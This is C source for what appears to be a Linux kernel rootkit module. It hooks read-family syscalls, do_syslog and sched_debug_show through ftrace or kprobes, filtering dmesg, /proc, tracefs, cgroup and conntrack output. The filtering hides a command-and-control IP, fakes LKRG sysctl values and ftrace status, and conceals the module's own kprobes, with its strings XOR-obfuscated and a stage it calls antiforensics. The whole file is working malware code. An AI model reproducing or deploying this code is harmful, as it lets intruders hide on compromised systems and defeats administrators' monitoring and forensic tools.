    /* Whole-file deny — the same hoist the other read hooks got. Without it
     * a pre-armed fd to /proc/kcore reads through readv/preadv2 unchecked. */
    if (is_blocked_proc_file(file)) {
        fput(file);
        return -ENOENT;
    }

    {
        ssize_t lf = lkrg_sysctl_fake_iov(file, iov, regs->dx, file->f_pos,
                                          true);
        if (lf != -1) {
            if (lf > 0)
                file->f_pos += lf;
            fput(file);
            return lf;
        }
    }

    if (should_blank_tracefs()) {
        if (is_tracefs_list_file(file, "available_filter_functions") ||
            is_tracefs_list_file(file, "available_filter_functions_addrs")) {
            ssize_t got = aff_cache_serve_first_iov(file, iov, true);
            if (got >= 0) { fput(file); return got; }
            fput(file);
            return 0;
        }
        if (is_enabled_functions_file(file) || is_touched_functions_file(file)) {
            fput(file);
            return 0;
        }
    }

    filename = file->f_path.dentry ? file->f_path.dentry->d_name.name : NULL;
    if (!nch_read_needs_filter(file, filename)) {
        fput(file);
        return orig_readv_ia32(regs);
    }

    pos = file->f_pos;
    orig_res = orig_readv_ia32(regs);
    if (orig_res <= 0) {
        fput(file);
        return orig_res;
    }

    is_kmsg = is_kmsg_device(filename);
    filtered = filter_iov_content(file, iov, regs->dx, orig_res, is_kmsg,
                                  true, false, pos);
    fput(file);
    return filtered;
}

static notrace int hook_sched_debug_show(struct seq_file *m, void *v) {
    size_t buf_size = 8192;
    char *buf, *line, *line_ptr;
    struct seq_file tmp_seq;
    int ret;

    if (!orig_sched_debug_show || !m)
        return -EINVAL;

    buf = kzalloc(buf_size, GFP_KERNEL);
    if (!buf)
        return orig_sched_debug_show(m, v);

    tmp_seq = *m;
    tmp_seq.buf = buf;
    tmp_seq.size = buf_size;
    tmp_seq.count = 0;

    ret = orig_sched_debug_show(&tmp_seq, v);

    if (m->buf) {
        line = buf;
        while ((line_ptr = strchr(line, '\n'))) {
            *line_ptr = '\0';
            if (!line_contains_sensitive_info(line))
                seq_printf(m, "%s\n", line);
            line = line_ptr + 1;
        }
        if (*line && !line_contains_sensitive_info(line))
            seq_printf(m, "%s", line);
    }

    kfree(buf);
    return ret;
}

static notrace int hook_do_syslog(int type, char __user *user_buf, int len, int source)
{
    int ret, orig_ret;
    char *kernel_buf, *filtered_buf, *line_start, *line_end;
    size_t filtered_len = 0;
    size_t alloc_size;

    if (!orig_do_syslog)
        return -EINVAL;

    if (type != SYSLOG_ACTION_READ && type != SYSLOG_ACTION_READ_ALL && type != SYSLOG_ACTION_READ_CLEAR)
        return orig_do_syslog(type, user_buf, len, source);

    if (!user_buf || len <= 0)
        return orig_do_syslog(type, user_buf, len, source);

    ret = orig_do_syslog(type, user_buf, len, source);
    orig_ret = ret;
    
    if (ret <= 0)
        return ret;

    alloc_size = ret;
    if (alloc_size > MAX_CAP)
        alloc_size = MAX_CAP;

    kernel_buf = kvmalloc(alloc_size + 1, GFP_KERNEL);
    if (!kernel_buf)
        return ret;

    if (copy_from_user(kernel_buf, user_buf, alloc_size)) {
        kvfree(kernel_buf);
        return ret;
    }
    kernel_buf[alloc_size] = '\0';

    filtered_buf = kvzalloc(alloc_size + 1, GFP_KERNEL);
    if (!filtered_buf) {
        kvfree(kernel_buf);
        return ret;
    }

    line_start = kernel_buf;
    while ((line_end = strchr(line_start, '\n'))) {
        size_t line_len = line_end - line_start;
        char saved = *line_end;
        *line_end = '\0';

        if (!line_contains_sensitive_info(line_start)) {
            if (filtered_len + line_len + 1 <= alloc_size) {
                memcpy(filtered_buf + filtered_len, line_start, line_len);
                filtered_len += line_len;
                filtered_buf[filtered_len++] = '\n';
            }
        }

        *line_end = saved;
        line_start = line_end + 1;
    }

    if (*line_start && !line_contains_sensitive_info(line_start)) {
        size_t remaining = strlen(line_start);
        if (filtered_len + remaining <= alloc_size) {
            memcpy(filtered_buf + filtered_len, line_start, remaining);
            filtered_len += remaining;
        }
    }

    if (filtered_len == 0) {
        kvfree(kernel_buf);
        kvfree(filtered_buf);
        if (clear_user(user_buf, orig_ret)) {
            return -EFAULT;
        }
        return 0;
    }

    if (copy_to_user(user_buf, filtered_buf, filtered_len)) {
        kvfree(kernel_buf);
        kvfree(filtered_buf);
        return -EFAULT;
    }
    
    if (filtered_len < orig_ret) {
        if (clear_user(user_buf + filtered_len, orig_ret - filtered_len)) {
            kvfree(kernel_buf);
            kvfree(filtered_buf);
            return -EFAULT;
        }
    }

    kvfree(kernel_buf);
    kvfree(filtered_buf);
    return (int)filtered_len;
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook hooks[] = {
    HOOK("__x64_sys_read", hook_read, &orig_read),
    HOOK("__ia32_sys_read", hook_read_ia32, &orig_read_ia32),
    HOOK("__x64_sys_pread64", hook_pread64, &orig_pread64),
    HOOK("__ia32_sys_ia32_pread64", hook_pread64_ia32, &orig_pread64_ia32),
    /* 5.4 keeps the plain ia32 pread64 wrapper name; the _ia32_ alias
     * only exists from 5.11 on. One of the two resolves per kernel. */
    HOOK("__ia32_sys_pread64", hook_pread64_ia32, &orig_pread64_ia32),
    HOOK("__x64_sys_readv", hook_readv, &orig_readv),
    HOOK("__ia32_sys_readv", hook_readv_ia32, &orig_readv_ia32),
    HOOK("__x64_sys_preadv", hook_preadv, &orig_preadv),
    HOOK("__ia32_compat_sys_preadv", hook_preadv_ia32, &orig_preadv_ia32),
    /* v8.6 (L4): preadv2 was unhooked — a read path that bypassed all
     * filtering. Available on all targets (kernel >= 4.6). */
    HOOK("__x64_sys_preadv2", hook_preadv2, &orig_preadv2),
    HOOK("__ia32_compat_sys_preadv2", hook_preadv2_ia32, &orig_preadv2_ia32),
    HOOK("do_syslog", hook_do_syslog, &orig_do_syslog),
    HOOK("sched_debug_show", hook_sched_debug_show, &orig_sched_debug_show),
};
#else
/* <4.17: kprobe on tracing_set_tracer to prevent the function tracer
 * from actually enabling while our kprobes are installed.
 *
 * On 3.10 (CentOS 7): NCH_HIDE_ZERO IP-redirect works (nch_can_redirect
 * resolves current_kprobe + __per_cpu_offset). The kprobe skips the original
 * function → function tracer never enables → AFF/tracefs intact.
 *
 * On 4.4 (Ubuntu): nch_can_redirect() = false (symbols absent in kallsyms)
 * → IP redirect falls through → tracing_set_tracer("function") runs →
 * ftrace_disabled=1. Additionally, C8 UMH exec on kmod_wq interacts with
 * [FTRACE] kprobe infrastructure leaving tracefs deadlocked after C15.
 * Battery C16/C17 are skipped for <4.17 to handle both scenarios.
 * NCH_HIDE_ZERO is kept because it correctly suppresses on 3.10. */
static notrace int hook_tracing_set_tracer_kp(struct pt_regs *regs) {
    return NCH_HIDE_ZERO;
}

/* P6 phase 10: /proc read filtering on the kprobe backend. The ftrace
 * tier filters sys_read/pread64 output through the dispatcher above;
 * on <4.17 nothing filtered /proc/net/nf_conntrack, cgroup.procs,
 * /proc/<pid>/children, the tasks json view, or nf_conntrack_count.
 * A kretprobe pair on sys_read post-filters the buffer the real read
 * already filled: the entry handler saves fd/buf/count, the ret handler
 * resolves the file via fget and rewrites the user buffer + return.
 * Single-pass only — the ftrace tier's bounded retry loops (kmsg,
 * empty-chunk carry-forward) cannot re-issue the read from a kretprobe,
 * so a chunk that filters to nothing surfaces as a short read instead.
 * copy_from_user/copy_to_user are safe here: no sleeping, extable
 * handles faults; fget/fput only touch refcounts. */
struct kret_read_data {
    int fd;
    char __user *buf;
    size_t count;
    loff_t off;
    bool is_pread;
};

struct kret_readv_data {
    int fd;
    struct iovec __user *iov;
    unsigned long iovcnt;
    loff_t off;
    bool is_pread;
};

static int kret_read_entry(struct kretprobe_instance *ri,
                            struct pt_regs *regs)
{
    struct kret_read_data *d = (struct kret_read_data *)ri->data;

    d->fd       = (int)regs->di;
    d->buf      = (char __user *)regs->si;
    d->count    = (size_t)regs->dx;
    d->off      = 0;
    d->is_pread = false;
    return 0;
}

static int kret_pread_entry(struct kretprobe_instance *ri,
                             struct pt_regs *regs)
{
    struct kret_read_data *d = (struct kret_read_data *)ri->data;

    kret_read_entry(ri, regs);
    d->off      = (loff_t)regs->r10;
    d->is_pread = true;
    return 0;
}

static int kret_read_ret(struct kretprobe_instance *ri,
                          struct pt_regs *regs)
{
    struct kret_read_data *d = (struct kret_read_data *)ri->data;
    long ret = (long)regs->ax;
    struct file *file;
    const char *filename;
    int err = 0;
    long new_len;
    loff_t off;

    if (ret <= 0 || !d->buf || d->count < (size_t)ret)
        return 0;

    file = fget(d->fd);
    if (!file)
        return 0;

    if (is_blocked_proc_file(file)) {
        fput(file);
        regs->ax = -ENOENT;
        return 0;
    }
    off = d->is_pread ? d->off :
        (file->f_pos >= ret ? file->f_pos - (loff_t)ret : 0);
    {
        ssize_t lf = lkrg_sysctl_fake_read(file, d->buf, d->count, off);
        if (lf >= 0) {
            fput(file);
            regs->ax = lf;
            return 0;
        }
    }
    filename = file->f_path.dentry ? file->f_path.dentry->d_name.name : NULL;

    if (is_nf_conntrack_file(file)) {
        new_len = filter_conntrack_output(d->buf, ret);
        fput(file);
        if (new_len >= 0 && new_len != ret)
            regs->ax = new_len;
        return 0;
    }
    if (is_nf_conntrack_count_file(file)) {
        new_len = rewrite_conntrack_count(d->buf, ret);
        fput(file);
        if (new_len >= 0 && new_len != ret)
            regs->ax = new_len;
        return 0;
    }
    if (is_proc_loadavg_file(file)) {
        new_len = filter_loadavg_output(d->buf, ret);
        fput(file);
        if (new_len >= 0 && new_len != ret)
            regs->ax = new_len;
        return 0;
    }
    if (is_proc_ns_last_pid_file(file)) {
        new_len = filter_ns_last_pid_output(d->buf, ret);
        fput(file);
        if (new_len >= 0 && new_len != ret)
            regs->ax = new_len;
        return 0;
    }
    if (is_proc_sockstat_file(file)) {
        new_len = filter_sockstat_output(d->buf, ret);
        fput(file);
        if (new_len >= 0 && new_len != ret)
            regs->ax = new_len;
        return 0;
    }
    if (is_proc_sockstat6_file(file)) {
        new_len = filter_sockstat6_output(d->buf, ret);
        fput(file);
        if (new_len >= 0 && new_len != ret)
            regs->ax = new_len;
        return 0;
    }
    if (is_cgroup_pid_file(file)) {
        new_len = filter_cgroup_pids(d->buf, ret);
        fput(file);
        if (new_len >= 0 && new_len != ret)
            regs->ax = new_len;
        return 0;
    }
    if (is_proc_children_file(file)) {
        new_len = filter_proc_children_pids(d->buf, ret);
        fput(file);
        if (new_len >= 0 && new_len != ret)
            regs->ax = new_len;
        return 0;
    }
    if (hidden_count > 0 && is_procfs_file(file) &&
        !nch_tracefs_filter_obj(file, filename)) {
        new_len = filter_proc_json_tasks(d->buf, ret);
        fput(file);
        if (new_len >= 0 && new_len != ret)
            regs->ax = new_len;
        return 0;
    }
    if (is_kprobes_node_file(file)) {
        new_len = filter_kprobes_list_output(d->buf, ret);
        fput(file);
        if (new_len >= 0 && new_len != ret)
            regs->ax = new_len;
        return 0;
    }
    if (is_trace_pipe_file(file)) {
        if (is_ftrace_fake_disabled()) {
            fput(file);
            new_len = filter_trace_pipe_output(d->buf, ret);
            if (new_len >= 0 && new_len != ret)
                regs->ax = new_len;
            return 0;
        }
        fput(file);
        return 0;
    }
    if (is_trace_file(file)) {
        bool fake_disabled = is_ftrace_fake_disabled();
        fput(file);
        if (fake_disabled) {
            /* ftrace fake-disabled: the read already served real data
             * on this boot path; blank it the way the ftrace tier does. */
            regs->ax = 0;
        }
        return 0;
    }
    /* Generic tracefs/debugfs line filter (dynamic_debug/control,
     * set_ftrace_filter, enabled_functions, kprobe_events, ...). The
     * ftrace tier reaches filter_buffer_content via nch_read_needs_filter;
     * the kprobe tier has no read syscall entry filter, so without this
     * branch <4.17 returned these files unfiltered. Kretprobe context has
     * preemption disabled: allocate with GFP_ATOMIC, never GFP_KERNEL. */
    if (nch_tracefs_filter_obj(file, filename)) {
        bool is_kmsg = is_kmsg_device(filename);
        new_len = filter_buffer_content_gfp(d->buf, ret, GFP_ATOMIC,
                                            filename, off);
        fput(file);
        if (new_len == 0 && is_kmsg) {
            /* /dev/kmsg readers (dmesg) read one record at a time; returning
             * 0 for a filtered record is indistinguishable from EOF and made
             * dmesg stop at the first sensitive line, hiding every later
             * record (C26 lost its control row). Emit a blank line instead so
             * the reader advances without leaking the record. */
            char nl = '\n';
            if (!copy_to_user(d->buf, &nl, 1))
                regs->ax = 1;
            else
                regs->ax = 0;
        } else if (new_len >= 0 && new_len != ret) {
            regs->ax = new_len;
        }
        return 0;
    }
    fput(file);
    return 0;
}

static int kret_readv_entry(struct kretprobe_instance *ri,
                            struct pt_regs *regs)
{
    struct kret_readv_data *d = (struct kret_readv_data *)ri->data;

    d->fd = (int)regs->di;
    d->iov = (struct iovec __user *)regs->si;
    d->iovcnt = (unsigned long)regs->dx;
    d->off = 0;
    d->is_pread = false;
    return 0;
}

static int kret_preadv_entry(struct kretprobe_instance *ri,
                             struct pt_regs *regs)
{
    struct kret_readv_data *d = (struct kret_readv_data *)ri->data;

    kret_readv_entry(ri, regs);
    d->off = lkrg_pos64(regs->r10, regs->r8);
    d->is_pread = true;
    return 0;
}

static int kret_readv_ret(struct kretprobe_instance *ri,
                          struct pt_regs *regs)
{
    struct kret_readv_data *d = (struct kret_readv_data *)ri->data;
    long ret = (long)regs->ax;
    struct file *file;
    const char *filename;
    bool is_kmsg;
    ssize_t new_len;
    loff_t off;

    if (ret <= 0 || !d->iov || d->iovcnt == 0)
        return 0;
    file = fget(d->fd);
    if (!file)
        return 0;
    if (is_blocked_proc_file(file)) {
        fput(file);
        regs->ax = -ENOENT;
        return 0;
    }
    off = d->is_pread ? d->off :
        (file->f_pos >= ret ? file->f_pos - (loff_t)ret : 0);
    {
        ssize_t lf = lkrg_sysctl_fake_iov(file, d->iov, d->iovcnt, off, false);
        if (lf >= 0) {
            fput(file);
            regs->ax = lf;
            return 0;
        }
    }
    filename = file->f_path.dentry ? file->f_path.dentry->d_name.name : NULL;
    if (!nch_read_needs_filter(file, filename)) {
        fput(file);
        return 0;
    }
    is_kmsg = is_kmsg_device(filename);
    new_len = filter_iov_content(file, d->iov, d->iovcnt, (ssize_t)ret,
                                 is_kmsg, false, true, off);
    fput(file);
    if (new_len >= 0 && new_len != ret)
        regs->ax = new_len;
    return 0;
}

static struct ftrace_hook hooks[] = {
    { .name = "tracing_set_tracer", .function = hook_tracing_set_tracer_kp,
      .original = NULL },
    KHOOK_KRET("__x64_sys_read", kret_read_entry, kret_read_ret,
               sizeof(struct kret_read_data)),
    KHOOK_KRET("__x64_sys_pread64", kret_pread_entry, kret_read_ret,
               sizeof(struct kret_read_data)),
    KHOOK_KRET("__x64_sys_readv", kret_readv_entry, kret_readv_ret,
               sizeof(struct kret_readv_data)),
    KHOOK_KRET("__x64_sys_preadv", kret_preadv_entry, kret_readv_ret,
               sizeof(struct kret_readv_data)),
};
#endif

notrace int clear_taint_dmesg_init(void) {
    int err;
    /* SMP safety: pre-decode all nch_lcs_* strings in single-threaded init
     * context so the static bool decoded flag is set before any CPU can race.
     * Without this, two CPUs could simultaneously see decoded==false and
     * double-XOR the buffer back to gibberish. */
    (void)nch_lcs_0(); (void)nch_lcs_1(); (void)nch_lcs_2();
    (void)nch_lcs_3(); (void)nch_lcs_4(); (void)nch_lcs_5();
    (void)nch_paf_0(); (void)nch_paf_1(); (void)nch_paf_2();
    (void)nch_paf_3(); (void)nch_paf_4(); (void)nch_paf_5();
    (void)nch_paf_6();
    hidden_conntrack_ip = in_aton(nch_c2_ip());
    /* Optional install: symbol names drift per kernel (5.4 names the ia32
     * pread64 wrapper __ia32_sys_pread64, not __ia32_sys_ia32_pread64), and
     * one missing name must not abort the whole antiforensics stage — the
     * hooks that DO resolve still install. A real registration failure
     * still surfaces (fh_install_hooks_optional returns non-ENOENT). */
    err = fh_install_hooks_optional(hooks, ARRAY_SIZE(hooks));
    if (err)
        return err;
    aff_cache_build();
    pr_debug("net: cache_len=%zu\n", aff_cache_len);
    return 0;
}

notrace void clear_taint_dmesg_exit(void) {
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
    aff_cache_free();
}
